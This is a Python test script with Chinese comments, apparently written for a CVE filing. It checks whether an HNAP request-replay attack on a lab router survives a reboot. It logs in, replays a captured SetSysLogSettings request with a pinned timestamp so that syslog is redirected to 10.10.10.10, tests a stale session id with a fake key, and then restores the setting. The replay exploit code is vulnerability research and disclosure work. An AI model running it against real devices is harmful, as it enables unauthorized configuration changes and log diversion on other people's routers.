"""hnap_e4_reboot_test.py — E4: 重启持久性验证 (CVE 申报补强)
前提: 靶机已重启(会话记录在 RAM 磁盘,重启即清;配置持久化); 管理员密码与 HNAP_PWD 一致

① 新登录 → Get 基线 → 重发 E1a 同参 Set(SysLog=true,10.10.10.10,钉1e9) → Get 验证变更生效
   = 未授权变更能力跨重启存活(攻击链不因重启消失); 同时即 ③ 新登录+钉1e9 重放仍OK
② 旧 uid (E2b S0 uid=YCGygDiWmV, 重启前登录; 注: 该会话重启前已因空闲超时<660s 死亡,
   本项为与 E7 "/var/session 重启即清" 的一致性验证, 非独立证据) + 任意密钥 → 预期 404
③ 同会话等值 ts 再重放复证

全请求统一钉 ts=1000000000 (实验铁律: 水位语义下更小 ts 必拒)
"""
import os
import sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from hnap_replay_test import send_action, wait_for_hnap
from hnap_set_replay_test import fresh_login, set_action, xmlval, PIN_TS

OLD_UID = "YCGygDiWmV"
FAKE_PRIV = "0" * 32
CAP = {"SysLog": "true", "IPAddress": "10.10.10.10"}   # E1a 捕获同参


def getp(action, priv, uid, tag):
    """钉 ts 的 Get(get_cfg 用新鲜 ts, 不合水位铁律, 故自建)"""
    code, res, text, _ = send_action(action, priv, uid, PIN_TS, tag)
    print("  %-22s HTTP=%s Result=%s" % (tag, code, res or "(空)"))
    return code, res, text


def main():
    if not wait_for_hnap(600):
        print("[-] 靶机未就绪, 中止")
        return 1
    cred = fresh_login()
    if cred is None:
        print("[-] 登录失败(所配密码/空密码均败)")
        return 2
    priv, uid = cred
    print("[S4] 新登录 uid=%s" % uid)

    code, res, text = getp("GetSysLogSettings", priv, uid, "e4_getsyslog_base")
    print("    基线: SysLog=%s IPAddress=%s (预期 false/空, 重启前已还原)"
          % (xmlval(text, "SysLog"), xmlval(text, "IPAddress")))

    code, res, text = getp("GetDeviceSettings", priv, uid, "e4_getdev_base")
    print("    基线: DeviceName=%s" % xmlval(text, "DeviceName"))

    print("[E4-1] 重发 E1a 同参 Set(钉1e9) — 即 ③ 新登录+钉ts 重放仍OK")
    code, res, _ = set_action("SetSysLogSettings", CAP, priv, uid, PIN_TS,
                              "e4_set_replay")
    r1 = (code == 200 and res == "OK")

    code, res, text = getp("GetSysLogSettings", priv, uid, "e4_getsyslog_after")
    print("    重放后: SysLog=%s IPAddress=%s"
          % (xmlval(text, "SysLog"), xmlval(text, "IPAddress")))
    r2 = (xmlval(text, "SysLog") == "true"
          and xmlval(text, "IPAddress") == "10.10.10.10")

    print("[E4-2] 旧 uid=%s + 任意密钥(钉1e9) 预期 404" % OLD_UID)
    code_old, res, _ = getp("GetNetworkStats", FAKE_PRIV, OLD_UID, "e4_olduid")
    r3 = (code_old == 404)

    print("[E4-3] 同会话等值 ts 再重放(复证)")
    code, res, _ = set_action("SetSysLogSettings", CAP, priv, uid, PIN_TS,
                              "e4_set_replay2")
    r4 = (code == 200 and res == "OK")

    print("[清理] 还原 SysLog=false")
    set_action("SetSysLogSettings", {"SysLog": "false", "IPAddress": ""},
               priv, uid, PIN_TS, "e4_restore")
    code, res, text = getp("GetSysLogSettings", priv, uid, "e4_restore_v")
    print("    还原后: SysLog=%s IPAddress=%s"
          % (xmlval(text, "SysLog"), xmlval(text, "IPAddress")))

    print("=== E4 判定 ===")
    print("① 重放跨重启生效(攻击链存活): %s (Set 200+OK=%s, 配置变为攻击者值=%s)"
          % ("OK" if r1 and r2 else "FAIL", r1, r2))
    print("② 旧 uid 404: %s (HTTP=%s)" % ("OK" if r3 else "FAIL", code_old))
    print("③ 同会话等值重放仍OK: %s" % ("OK" if r4 else "FAIL"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
